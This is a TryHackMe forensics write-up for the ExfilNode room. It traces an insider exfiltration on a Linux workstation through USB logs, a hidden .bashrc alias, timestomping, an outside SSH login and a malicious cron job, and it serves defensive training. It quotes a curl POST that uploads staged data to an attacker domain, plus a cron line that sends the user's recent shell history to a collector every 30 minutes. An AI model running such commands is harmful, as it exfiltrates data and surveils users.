---
title: "TryHackMe: ExfilNode - Linux Disk Forensics & Insider Threat Investigation"
description: "A comprehensive Linux disk forensics write-up reconstructing an insider data exfiltration incident on Liam-PC, exposing USB staging, hidden .bashrc aliases, anti-forensics timestomping, unauthorized SSH access, and a double-cross cron job."
date: 2027-01-01
platform: "TryHackMe"
difficulty: "Medium"
category: "Linux Disk Forensics / Insider Threat"
tags: ["linux-forensics", "dfir", "insider-threat", "usb-forensics", "timestomping", "persistence", "cron", "ssh", "mitre-attck"]
featured: true
draft: false
tools: ["Linux Terminal", "cat", "grep", "ls", "find", "stat"]
room_url: "https://tryhackme.com/room/exfilnode"
---

# ExfilNode — CTF Writeup

---

## Scenario Overview

The previous room (*DiskFiltration*) showed Liam's involvement in the data exfiltration from TECH THM using his company-provided Windows workstation. He could still argue that he was framed because he did not own that machine. So the investigators turned to Liam's **personal Linux workstation**, suspected of handling the exfiltrated data.

Because it was his own machine, Liam had full control over covering his tracks. The disk shows that he was not careful enough, and it also reveals something else: the external entity he worked with **double-crossed him**.

### Evidence used

| Artifact (under `/mnt/liam_disk`) | What it holds |
|---|---|
| `var/log/auth.log` | Logins, sudo sessions, SSH activity, account creation |
| `var/log/syslog` | Kernel messages, including USB events |
| `etc/timezone` | Time zone of the machine |
| `home/liam/.bashrc` | Shell configuration and aliases |
| `home/liam/.bash_history` | Commands typed by Liam |
| `etc/hosts` | Manual name-to-IP mappings |
| `home/liam/mth` | A text file Liam created |
| `home/liam/Public/.hidden/` | Hidden folder with suspicious files |
| `var/spool/cron/crontabs/liam` | Scheduled jobs for Liam's account |

> **Reading the times:** the logs use the `-05:00` offset (local time, see Q2). `stat` prints in UTC, so UTC times are converted by subtracting 5 hours where they are compared with the logs.

---

## Attack Chain Overview

```
[1] Login (10:59:07)
    └─ liam logs in on the desktop (GDM), session 2

[2] USB inserted (10:59:25)
    └─ "Disk 2.0", serial 2651931097993496666

[3] Copy the stolen data (.bashrc alias)
    └─ transferfiles → cp -r "/media/liam/46E8E28DE8E27A97/Critical Data TECH THM" /home/liam/Documents/Data

[4] Upload to the external server
    └─ curl -X POST -d @/home/liam/Documents/Data http://tehc-thm.thm/upload
    └─ tehc-thm.thm → 5.45.102.93 (manual /etc/hosts entry)

[5] Payment request + anti-forensics
    └─ Note to Henry asking for $10000 (file "mth")
    └─ Timestomped files in /home/liam/Public/.hidden/

[6] USB removed (11:44:00)

[7] The double-cross (14:04 → cron)
    └─ SSH server appears on the machine, login as liam from 94.102.51.15 (14:06:13)
    └─ Cron job sends Liam's username and recent commands to 192.168.1.23/logger.php every 30 minutes
```

---

## Question 1 — When did Liam last log into the system?

### Command

```bash
cat /mnt/liam_disk/var/log/auth.log | grep -ia session | grep -ia liam
```

### Evidence

Filtering `auth.log` for session events that mention `liam` shows his desktop login:

```
2025-02-28T10:59:07.256580-05:00 Liam-PC gdm-password]: gkr-pam: stashed password to try later in open session
2025-02-28T10:59:07.276136-05:00 Liam-PC gdm-password]: pam_unix(gdm-password:session): session opened for user liam(uid=1000) by liam(uid=0)
2025-02-28T10:59:07.286323-05:00 Liam-PC systemd-logind[718]: New session 2 of user liam.
```

The password was accepted at the login screen (GDM), a session for `liam` (`uid=1000`) was opened, and `systemd-logind` created session 2, all within the same second: `10:59:07`. The later entries in the same output show root sessions opened through `sudo` by `liam` (`11:07:21`, `11:11:38`), and a `liam` SSH session at `14:06:13` is Q13: that one came from an external IP, so it was not Liam logging in himself.

### Answer

```
2025-02-28 10:59:07
```
![Answer](../images/ExfilNode-1.png)

---

## Question 2 — What was the timezone of Liam's device?

### Command

```bash
cat /mnt/liam_disk/etc/timezone
```

### Evidence

```
America/Toronto
```

This fits the `-05:00` offset in every log timestamp, which is Eastern Standard Time in February. It is also how the UTC values printed by `stat` later are converted to local time.

### Answer

```
America/Toronto
```
![Answer](../images/ExfilNode-2.png)

---

## Question 3 — What is the serial number of the USB inserted by Liam?

### Command

```bash
grep -ia usb /mnt/liam_disk/var/log/syslog
```

### Evidence

When a USB device is plugged in, the kernel logs its identity in `syslog`:

```
2025-02-28T10:59:25.128554-05:00 Liam-PC kernel: usb 1-1: new high-speed USB device number 2 using ehci-pci
2025-02-28T10:59:25.473110-05:00 Liam-PC kernel: usb 1-1: New USB device found, idVendor=346d, idProduct=5678, bcdDevice= 2.00
2025-02-28T10:59:25.473128-05:00 Liam-PC kernel: usb 1-1: New USB device strings: Mfr=1, Product=2, SerialNumber=3
2025-02-28T10:59:25.473130-05:00 Liam-PC kernel: usb 1-1: Product: Disk 2.0
2025-02-28T10:59:25.473131-05:00 Liam-PC kernel: usb 1-1: Manufacturer: USB
2025-02-28T10:59:25.473132-05:00 Liam-PC kernel: usb 1-1: SerialNumber: 2651931097993496666
```

| Field | Value |
|---|---|
| Vendor : Product ID | `346d : 5678` |
| Product | `Disk 2.0` |
| Manufacturer | `USB` |
| **Serial number** | **`2651931097993496666`** |

The serial number identifies this specific stick, so it can be matched against the USB artifacts found on the company workstation.

**MITRE ATT&CK:** T1052.001 — Exfiltration Over Physical Medium: Exfiltration over USB

### Answer

```
2651931097993496666
```
![Answer](../images/ExfilNode-3.png)

---

## Question 4 — When was the USB connected to the system?

### Command

```bash
grep -ia usb /mnt/liam_disk/var/log/syslog
```

### Evidence

The kernel line that confirms the drive was recognized as a storage device:

```
2025-02-28T10:59:25.492308-05:00 Liam-PC kernel: usb-storage 1-1:1.0: USB Mass Storage device detected
```

The whole sequence (new device, device strings, mass storage detected) happened in the same second: `10:59:25`. That was about **18 seconds after the login** at `10:59:07`.

### Answer

```
2025-02-28 10:59:25
```
![Answer](../images/ExfilNode-4.png)

---

## Question 5 — What command was executed when Liam ran `transferfiles`?

### Command

```bash
cat /mnt/liam_disk/home/liam/.bashrc
```

### Evidence

`transferfiles` is not a program, it is an **alias** defined on the last line of `.bashrc`:

```bash
alias transferfiles="cp -r \"/media/liam/46E8E28DE8E27A97/Critical Data TECH THM\" /home/liam/Documents/Data"
```

| Part | Meaning |
|---|---|
| `cp -r` | Copy recursively |
| `/media/liam/46E8E28DE8E27A97/` | Mount point of a removable drive (the USB, Q3–Q4) |
| `Critical Data TECH THM` | The company data folder on that drive |
| `/home/liam/Documents/Data` | Destination on Liam's machine |

Hiding the copy behind an alias matters for the investigation: `.bash_history` (Q6) records only the word `transferfiles`, not the `cp` command behind it. Someone reading only the history would not see what was copied or where.

**MITRE ATT&CK:** T1546.004 — Event Triggered Execution: Unix Shell Configuration Modification (alias in `.bashrc`) | T1074.001 — Data Staged: Local Data Staging

### Answer

```
cp -r \"/media/liam/46E8E28DE8E27A97/Critical Data TECH THM\" /home/liam/Documents/Data
```
![Answer](../images/ExfilNode-5.png)

---

## Question 6 — What command did Liam execute to transfer the exfiltrated files to an external server?

### Command

```bash
cat /mnt/liam_disk/home/liam/.bash_history
```

### Evidence

The visible part of Liam's shell history, in order:

| # | Command | Note |
|---|---|---|
| 1 | `apt update` | |
| 2 | `apt upgrade` | |
| 3 | `lsusb` | Lists USB devices |
| 4 | `transferfiles` | The alias from Q5 |
| 5 | `set -o history` | First letter partly hidden by the screenshot's UI |
| 6 | **`curl -X POST -d @/home/liam/Documents/Data http://tehc-thm.thm/upload`** | Upload |
| 7 | `ls`, `ls -la` | |
| 8 | `sudo ps aux` | Running processes |
| 9 | `cd /Documents`, `ls`, `lsblk`, `sudo df -h`, `whoami` | Disks and user checks |
| 10 | `sudo ls -ld .hidden/` | Q11 |
| 11 | `sudo nano mth` | Q8–Q9 |
| 12 | `ls`, `ss -tulnp` | Listening sockets |

The upload command:

```bash
curl -X POST -d @/home/liam/Documents/Data http://tehc-thm.thm/upload
```

| Part | Meaning |
|---|---|
| `-X POST` | Send an HTTP POST request |
| `-d @/home/liam/Documents/Data` | Use the content of the local `Data` path (the copied files) as the request body |
| `http://tehc-thm.thm/upload` | The external server's upload endpoint (plain HTTP) |

It follows `transferfiles` directly: copy the data from the USB, then send it out. The history records the command but not whether the server accepted it, and `.bash_history` carries no timestamps, so the time of the upload is not shown here. The domain `tehc-thm.thm` is a look-alike of the company name "tech-thm" with two letters swapped.

**MITRE ATT&CK:** T1048.003 — Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol

### Answer

```
curl -X POST -d @/home/liam/Documents/Data http://tehc-thm.thm/upload
```
![Answer](../images/ExfilNode-6.png)

---

## Question 7 — What is the IP address of the domain the files were transferred to?

### Command

```bash
cat /mnt/liam_disk/etc/hosts
```

### Evidence

```
127.0.0.1   localhost
127.0.1.1   Liam-PC
5.45.102.93 tehc-thm.thm
```

The last line is a manual entry that maps the exfiltration domain directly to an IP address. A name listed in `/etc/hosts` is normally resolved locally, so no DNS query for it needs to be sent, which keeps the domain out of DNS logs. Anyone inspecting this machine's configuration finds the destination in one place.

### Answer

```
5.45.102.93
```
![Answer](../images/ExfilNode-7.png)

---

## Question 8 — Which directory was the user in when they created the file `mth`?

### Commands

```bash
ls /mnt/liam_disk/home/liam/
cat /mnt/liam_disk/home/liam/.bashrc | tail -n 1
```

### Evidence

The history shows `sudo nano mth`: the file name is **relative**, so `nano` creates it in whatever directory the shell is currently in. Listing Liam's home directory shows where it ended up:

```
Desktop  Documents  Downloads  Music  Pictures  Public  Templates  Videos  mth  snap
```

`mth` sits directly in `/home/liam`, so that was the working directory when it was created. (The history has a `cd /Documents` a few lines earlier; that is an absolute path, and since the file is in `/home/liam`, the shell was evidently still in `/home/liam`, most likely because that `cd` failed.)

### Answer

```
/home/liam
```
![Answer](../images/ExfilNode-8.png)

---

## Question 9 — How much in USD was Henry supposed to give Liam for the exfiltration task?

### Command

```bash
cat /mnt/liam_disk/home/liam/mth
```

### Evidence

The file contains a short message:

```
Hi Henry,

I hope you are doing well. As the work is now done, could you please transfer me the promised $10000?

Thanks
Henry
```

It is a payment request from Liam to **Henry**, the external entity helping him, asking for the promised **$10000** now that "the work is now done". This ties Liam's actions to payment, which removes the "I was framed" explanation and shows a financial motive. The message is addressed to Henry but is signed "Henry", which looks like a slip in the file.

### Answer

```
10000
```
![Answer](../images/ExfilNode-9.png)

---

## Question 10 — When was the USB disconnected?

### Command

```bash
grep -ia usb /mnt/liam_disk/var/log/syslog
```

### Evidence

```
2025-02-28T11:44:00.456653-05:00 Liam-PC kernel: usb 1-1: USB disconnect, device number 2
2025-02-28T11:44:00.500045-05:00 Liam-PC udisksd[719]: Couldn't find existing drive object for device /sys/devices/pci0000:00/0000:00:11.0/0000:02:03.0/usb1/1-1/...block/sdb
```

The drive was connected from `10:59:25` to `11:44:00`, about **44 minutes 35 seconds**. The copy (Q5) and the upload (Q6) had to happen in that window, because the source path is the USB's mount point.

### Answer

```
2025-02-28 11:44:00
```
![Answer](../images/ExfilNode-10.png)

---

## Question 11 — What is the full path of the `.hidden/` directory Liam listed?

### Command

```bash
sudo find /mnt/liam_disk/home/ -iname "*hidden*"
```

### Evidence

The history has `sudo ls -ld .hidden/`. Searching the home directories for that name returns two matches:

```
/mnt/liam_disk/home/liam/.hidden
/mnt/liam_disk/home/liam/Public/.hidden
```

The one that matters is the folder inside `Public`: it is the one that contains the files examined in Q12, the ones with tampered timestamps. Its location:

> **Note:** the history only records a relative path (`.hidden/`), so by itself it doesn't show which of the two folders Liam listed. The answer below is the `Public` location, based on the content of that folder (Q12).

### Answer

```
/home/liam/Public
```
![Answer](../iimagesmgs/ExfilNode-11.png)

---

## Question 12 — Which files in the `.hidden/` directory are likely timestomped?

### Commands

```bash
ls /mnt/liam_disk/home/liam/Public/.hidden
stat /mnt/liam_disk/home/liam/Public/.hidden/file3.txt
stat /mnt/liam_disk/home/liam/Public/.hidden/file7.txt
```

### Evidence

The folder contains eight empty-looking files: `file3.txt` to `file10.txt`. `stat` on `file3.txt` and `file7.txt`:

| | `file3.txt` | `file7.txt` |
|---|---|---|
| Size | `0` | `0` |
| Access | `2017-03-12 14:22:00.000000000` | `2001-01-16 14:31:05.000000000` |
| Modify | `2017-03-12 14:22:00.000000000` | `2001-01-16 14:31:05.000000000` |
| **Change** | `2025-02-28 16:39:26.013461467` | `2025-02-28 16:40:10.215184831` |
| **Birth** | `2025-02-28 16:36:09.352823302` | `2025-02-28 16:36:09.356823366` |

**Why these two are timestomped:**

1. **Modify is earlier than Birth.** Both files were created on 2025-02-28 (Birth), yet claim to have been last modified in 2017 and in 2001. A file cannot be modified before it exists.
2. **Round timestamps.** Access and Modify are exact to the second, with `.000000000` nanoseconds. Real activity produces irregular nanosecond values; a clean value like this is what a tool such as `touch -d` writes.
3. **Change time gives it away.** The Change time (`ctime`) records the last time the file's *metadata* was altered and can't be set with `touch`. It shows the timestamps were rewritten on `2025-02-28` at `16:39:26` and `16:40:10` UTC, i.e. **3 min 17 s and 4 min 1 s after the files were created**.

Converted to local time (UTC−5), the files were created at `11:36:09` and their timestamps were altered at `11:39:26` and `11:40:10`, all while the USB was still connected (it was removed at `11:44:00`). Making files look like they date from 2001 and 2017 is a way to bury activity among old data.

**MITRE ATT&CK:** T1070.006 — Indicator Removal: Timestomp

### Answer

```
file3.txt,file7.txt
```
![Answer](../images/ExfilNode-12.png)

---

## Question 13 — Which IP address connected via SSH to Liam's machine a few hours after the exfiltration?

### Command

```bash
grep -ia sshd /mnt/liam_disk/var/log/auth.log
```

### Evidence

```
2025-02-28T14:04:27.260731-05:00 Liam-PC useradd[6657]: new user: name=sshd, UID=122, GID=65534, home=/run/sshd, shell=/usr/sbin/nologin, from=none
2025-02-28T14:05:02.102628-05:00 Liam-PC sshd[7462]: Server listening on :: port 22.
2025-02-28T14:06:13.170426-05:00 Liam-PC sshd[7640]: Accepted password for liam from 94.102.51.15 port 50974 ssh2
2025-02-28T14:06:13.175026-05:00 Liam-PC sshd[7640]: pam_unix(sshd:session): session opened for user liam(uid=1000) by liam(uid=0)
2025-02-28T14:15:10.911400-05:00 Liam-PC sshd[7714]: Received disconnect from 94.102.51.15 port 50974:11: disconnected by user
2025-02-28T14:15:10.914442-05:00 Liam-PC sshd[7714]: Disconnected from user liam 94.102.51.15 port 50974
2025-02-28T14:15:10.914442-05:00 Liam-PC sshd[7640]: pam_unix(sshd:session): session closed for user liam
```

| Time | Event |
|---|---|
| `14:04:27` | The `sshd` system user is created, which is what installing the OpenSSH server does |
| `14:05:02` | SSH server is listening on port 22 |
| **`14:06:13`** | **`Accepted password for liam` from `94.102.51.15`** |
| `14:15:10` | The remote user disconnects (session of about 9 minutes) |

The login used **Liam's own password**, from an IP address that appears nowhere else in the evidence, about **2 hours 22 minutes** after the USB was removed and 106 seconds after the `sshd` account appeared. The entity that received the data (or someone working with it) had remote access to Liam's machine, which is the first sign of the double-cross. This is the reason the 14:06 session can't be counted as Liam's last login in Q1.

**MITRE ATT&CK:** T1021.004 — Remote Services: SSH | T1078.003 — Valid Accounts: Local Accounts

### Answer

```
94.102.51.15
```
![Answer](../images/ExfilNode-13.png)

---

## Question 14 — Which cron job did the external entity set up inside Liam's machine?

### Command

```bash
cat /mnt/liam_disk/var/spool/cron/crontabs/liam
```

### Evidence

After the default comments, the user crontab contains one line:

```
*/30 * * * * curl -s -X POST -d "$(whoami):$(tail -n 5 ~/.bash_history)" http://192.168.1.23/logger.php
```

| Part | Meaning |
|---|---|
| `*/30 * * * *` | Every 30 minutes |
| `curl -s -X POST` | Silent HTTP POST |
| `$(whoami)` | The account name running the job |
| `$(tail -n 5 ~/.bash_history)` | The last five commands from the history file |
| `http://192.168.1.23/logger.php` | A collector script that logs what it receives |

Every half hour the job sends Liam's username and his **five most recent commands** to a logging script. It is a way of **monitoring Liam's machine**, and it also captures anything he types in commands, such as passwords in arguments or the addresses of other servers. The destination is a private (RFC 1918) address. The crontab's own time of creation isn't shown in the evidence; the order of events (the only remote login is Q13, after the exfiltration) points to this being set up after that access.

**MITRE ATT&CK:** T1053.003 — Scheduled Task/Job: Cron | T1056 — Input Capture (command history)

### Answer

```
*/30 * * * * curl -s -X POST -d "$(whoami):$(tail -n 5 ~/.bash_history)" http://192.168.1.23/logger.php
```
![Answer](../images/ExfilNode-14.png)

---

## Full Timeline (February 28, 2025, local time UTC−5)

| Time | Event | Source |
|---|---|---|
| `10:59:07` | `liam` logs in on the desktop (session 2) | `auth.log` |
| `10:59:25` | USB "Disk 2.0" (serial `2651931097993496666`) connected | `syslog` |
| — (during USB connection) | `transferfiles` copies `Critical Data TECH THM` to `/home/liam/Documents/Data` | `.bashrc`, `.bash_history` |
| — | `curl -X POST ... http://tehc-thm.thm/upload` | `.bash_history` |
| — | `mth` note to Henry asking for `$10000` | `home/liam/mth` |
| `11:36:09` | Files in `Public/.hidden/` created | `stat` Birth (16:36:09 UTC) |
| `11:39:26` / `11:40:10` | `file3.txt` / `file7.txt` metadata changed (timestomping exposed) | `stat` Change (16:39:26 / 16:40:10 UTC) |
| `11:44:00` | USB disconnected | `syslog` |
| `14:04:27` | `sshd` user created (SSH server installed) | `auth.log` |
| `14:05:02` | SSH listening on port 22 | `auth.log` |
| `14:06:13` | SSH login as `liam` from `94.102.51.15` | `auth.log` |
| `14:15:10` | SSH session ends | `auth.log` |
| — | Cron job reporting to `192.168.1.23/logger.php` every 30 minutes | `crontabs/liam` |

Rows marked `—` have no time in the evidence: `.bash_history` carries no timestamps.

---

## Indicators of Compromise (IOCs)

| Type | Value | Description |
|---|---|---|
| Host | `Liam-PC` | Liam's personal workstation |
| Account | `liam` (`uid=1000`) | Insider's account, later used over SSH by a third party |
| USB | Serial `2651931097993496666`, ID `346d:5678`, "Disk 2.0" | Device used to move the data |
| Volume | `/media/liam/46E8E28DE8E27A97/` | Mount point of the drive |
| Folder | `Critical Data TECH THM` | Stolen data folder |
| Path | `/home/liam/Documents/Data` | Local staging folder |
| Alias | `transferfiles` in `.bashrc` | Hides the `cp` command |
| Domain | `tehc-thm[.]thm` → `5[.]45[.]102[.]93` | Exfiltration server, manual `/etc/hosts` entry |
| Command | `curl -X POST -d @/home/liam/Documents/Data http://tehc-thm[.]thm/upload` | Upload |
| File | `/home/liam/mth` | Payment request for `$10000` to Henry |
| Path | `/home/liam/Public/.hidden/` | Hidden folder with timestomped `file3.txt`, `file7.txt` |
| IP | `94[.]102[.]51[.]15` | Remote SSH login as `liam` at `14:06:13` |
| Account | `sshd` (UID 122) | Created at `14:04:27` when the SSH server was installed |
| Cron | `*/30 * * * * curl -s -X POST -d "$(whoami):$(tail -n 5 ~/.bash_history)" http://192[.]168[.]1[.]23/logger[.]php` | Monitoring job |

---

## Commands Reference

```bash
# Q1: Last login
cat /mnt/liam_disk/var/log/auth.log | grep -ia session | grep -ia liam

# Q2: Timezone
cat /mnt/liam_disk/etc/timezone

# Q3 / Q4 / Q10: USB connect and disconnect
grep -ia usb /mnt/liam_disk/var/log/syslog

# Q5: The transferfiles alias
cat /mnt/liam_disk/home/liam/.bashrc

# Q6: Liam's command history
cat /mnt/liam_disk/home/liam/.bash_history

# Q7: Manual host mapping
cat /mnt/liam_disk/etc/hosts

# Q8: Where "mth" lives
ls /mnt/liam_disk/home/liam/
cat /mnt/liam_disk/home/liam/.bashrc | tail -n 1

# Q9: The note
cat /mnt/liam_disk/home/liam/mth

# Q11: Find hidden folders
sudo find /mnt/liam_disk/home/ -iname "*hidden*"

# Q12: Timestomping check
ls /mnt/liam_disk/home/liam/Public/.hidden
stat /mnt/liam_disk/home/liam/Public/.hidden/file3.txt
stat /mnt/liam_disk/home/liam/Public/.hidden/file7.txt

# Q13: SSH activity
grep -ia sshd /mnt/liam_disk/var/log/auth.log

# Q14: User crontab
cat /mnt/liam_disk/var/spool/cron/crontabs/liam
```

> Tip from the room: if `grep` reports `binary file matches`, use `grep -a` so the log is treated as text.

---

## MITRE ATT&CK Mapping

| Phase | Technique ID | Technique Name | Evidence |
|---|---|---|---|
| Collection / Exfiltration | T1052.001 | Exfiltration Over Physical Medium: Exfiltration over USB | "Disk 2.0" USB |
| Collection | T1074.001 | Data Staged: Local Data Staging | `cp -r ... /home/liam/Documents/Data` |
| Defense Evasion | T1546.004 | Unix Shell Configuration Modification | `transferfiles` alias |
| Exfiltration | T1048.003 | Exfiltration Over Unencrypted Non-C2 Protocol | `curl -X POST` to `http://tehc-thm.thm/upload` |
| Defense Evasion | T1070.006 | Indicator Removal: Timestomp | `file3.txt`, `file7.txt` |
| Lateral Movement / Initial Access | T1021.004 | Remote Services: SSH | Login from `94.102.51.15` |
| Initial Access | T1078.003 | Valid Accounts: Local Accounts | Accepted password for `liam` |
| Persistence | T1053.003 | Scheduled Task/Job: Cron | `*/30 * * * *` job |
| Collection | T1056 | Input Capture | Last 5 history lines sent to `logger.php` |

---

## Recommendations

1. **Treat the insider case as established** — the disk ties Liam to the copy, the upload, the payment request and the attempts to hide it. Preserve the image and its hashes, and hand the evidence to legal.
2. **Block the infrastructure** — `tehc-thm.thm` and `5.45.102.93` (exfiltration), and `94.102.51.15` (the remote SSH login). Search proxy and DNS logs for any other host that contacted them.
3. **Control removable media** — restrict USB mass storage on corporate machines and alert when an unapproved device (for example vendor `346d`) is attached.
4. **Watch for data leaving over HTTP** — uploads by `curl` or similar tools to unknown domains, especially over plain HTTP, should alert.
5. **Check shell configuration files** — aliases in `.bashrc` can conceal the real commands; audit them, and log commands through `auditd` instead of relying on `.bash_history`, which is easy to edit and has no timestamps (`HISTTIMEFORMAT` helps).
6. **Compare MACB times in forensic triage** — Modify earlier than Birth, and round `.000000000` timestamps, are quick indicators of timestomping, and the Change time exposes it.
7. **For the machine itself** — remove the cron job and the SSH server, rotate every credential used on it, and assume whoever logged in from `94.102.51.15` could read everything Liam ran afterwards.
8. **Investigate Henry and the external party** — the payment request and the later access suggest a falling-out; the logger at `192.168.1.23` shows the other party was tracking Liam's activity.

---

*Writeup produced as part of SOC Analyst training — TryHackMe: ExfilNode*